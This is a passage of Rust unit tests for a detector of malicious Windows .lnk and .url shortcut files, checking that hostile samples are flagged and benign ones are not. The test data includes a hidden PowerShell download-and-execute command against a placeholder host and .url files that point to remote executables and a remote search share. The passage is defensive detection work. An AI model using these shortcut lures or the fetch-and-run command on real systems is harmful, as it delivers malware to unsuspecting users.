        let ps = lnk(0x08 | 0x20, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "-w hidden -nop -c iex(iwr http://x.example/a)");
        assert_eq!(rules(lnk_findings(&ps)), ["builtin.lnk_runs_script"]);
        // Ordinary shortcuts: an app, and PowerShell opened plainly.
        let app = lnk(0x08, "..\\Program Files\\Zalo\\Zalo.exe", "");
        assert!(lnk_findings(&app).is_empty());
        let plain = lnk(0x08 | 0x20, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "-NoExit");
        assert!(lnk_findings(&plain).is_empty());
        assert!(parse_lnk(b"not a shortcut").is_none());
    }

    #[test]
    fn internet_shortcuts_to_remote_programs() {
        let bad = b"[InternetShortcut]\r\nURL=file://203.0.113.9/share/update.exe\r\n";
        assert_eq!(rules(url_findings("Hoa don.url", bad)), ["builtin.url_remote_program"]);
        let search = b"[InternetShortcut]\r\nURL=search-ms:query=hoa%20don&crumb=location:\\\\203.0.113.9\\share\r\n";
        assert_eq!(rules(url_findings("a.url", search)), ["builtin.url_remote_program"]);
        let ok = b"[InternetShortcut]\r\nURL=https://dichvucong.gov.vn/\r\n";
        assert!(url_findings("Dich vu cong.url", ok).is_empty());
    }
}
